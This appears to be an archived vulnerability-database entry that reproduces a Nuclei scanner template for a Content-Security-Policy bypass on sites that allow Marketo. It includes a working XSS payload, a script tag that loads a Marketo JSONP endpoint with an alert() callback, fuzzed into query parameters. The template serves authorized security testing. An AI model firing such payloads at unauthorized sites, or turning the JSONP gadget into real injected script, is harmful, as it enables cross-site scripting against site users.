---
title: 'marketo-app-csp-bypass: Content-Security-Policy Bypass - Marketo App'
cve: ''
severity: 中危
type: ''
vendor: ''
product: marketo app
published: '2025-08-01'
poc: Public
language: yaml
source: https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/marketo-app-csp-bypass.yaml
biupoc_url: https://poc.biu.life/ti/N5tBqSqbil5G4Iv_M8uVcvcyBF8uwzgaFjAu7MKYYi6VPrIAb_zvv6lY3OSDMLHAQ1yS_bnYSpZgZYpPtGKhmi7o-kiAF2JhrKW6xUNYFkU7zmvVeA
references:
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://experienceleaguecommunities.adobe.com/marketo-27/content-security-policy-response-header-on-landing-pages-180149
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
---

# marketo-app-csp-bypass: Content-Security-Policy Bypass - Marketo App

> 数据来源：[BiuPoC](https://poc.biu.life/ti/N5tBqSqbil5G4Iv_M8uVcvcyBF8uwzgaFjAu7MKYYi6VPrIAb_zvv6lY3OSDMLHAQ1yS_bnYSpZgZYpPtGKhmi7o-kiAF2JhrKW6xUNYFkU7zmvVeA) ｜ 归档时间：2026-12-09
> 仅用于安全研究与授权测试，请勿用于未授权访问。

## 概要

- **危害等级**：中危
- **影响产品**：marketo app
- **收录日期**：2025-08-01
- **PoC 状态**：Public

## 描述

No description available.

## PoC

```yaml
id: marketo-app-csp-bypass

info:
  name: Content-Security-Policy Bypass - Marketo App
  author: renniepak,DhiyaneshDK
  severity: medium
  reference:
    - https://github.com/renniepak/CSPBypass/blob/main/data.tsv
  metadata:
    verified: true
  tags: xss,csp-bypass,marketo-app,vuln

flow: http(1) && headless(1)

http:
  - method: GET
    path:
      - "{{BaseURL}}"

    matchers:
      - type: word
        part: header
        words:
          - "Content-Security-Policy"
          - "marketo.com"
        condition: and
        internal: true

headless:
  - steps:
      - action: navigate
        args:
          url: "{{BaseURL}}"

      - action: waitdialog
        name: marketo_app_csp_xss
        args:
          max-duration: 5s

    payloads:
      injection:
        - '<script src="https://app-sjint.marketo.com/index.php/form/getKnownLead?callback=alert()"></script>'

    fuzzing:
      - part: query
        type: replace
        mode: single
        fuzz:
          - "{{url_encode(injection)}}"

    matchers:
      - type: dsl
        dsl:
          - "marketo_app_csp_xss == true"
# digest: 4b0a00483046022100a160b556719cf0c239865bddeef6f931229844ba112cce6d43c36994b5e197cc022100f4bed0cbefa4ee9015bb9b13eaeab30d21a3154f37472115fd15047b98c7c9f1:922c64590222798bb761d5b6d8e72950
```

独立文件：[`pocs/2025/2025_marketo-app-csp-bypass-content-security-policy-bypass-marketo-app.yaml`](../../pocs/2025/2025_marketo-app-csp-bypass-content-security-policy-bypass-marketo-app.yaml)


## 参考链接

- 来源：https://github.com/projectdiscovery/nuclei-templates/blob/main/dast/vulnerabilities/xss/csp-bypass/marketo-app-csp-bypass.yaml
- https://github.com/bhaveshk90/Content-Security-Policy-CSP-Bypass-Techniques
- https://www.cobalt.io/blog/csp-and-bypasses
- https://portswigger.net/research/using-form-hijacking-to-bypass-csp
- https://experienceleaguecommunities.adobe.com/marketo-27/content-security-policy-response-header-on-landing-pages-180149
- https://www.intigriti.com/researchers/blog/hacking-tools/content-security-policy-csp-bypasses
- https://medium.com/@instatunnel/content-security-policy-bypass-1-000-ways-to-break-your-csp-%EF%B8%8F-ddbda5f96924
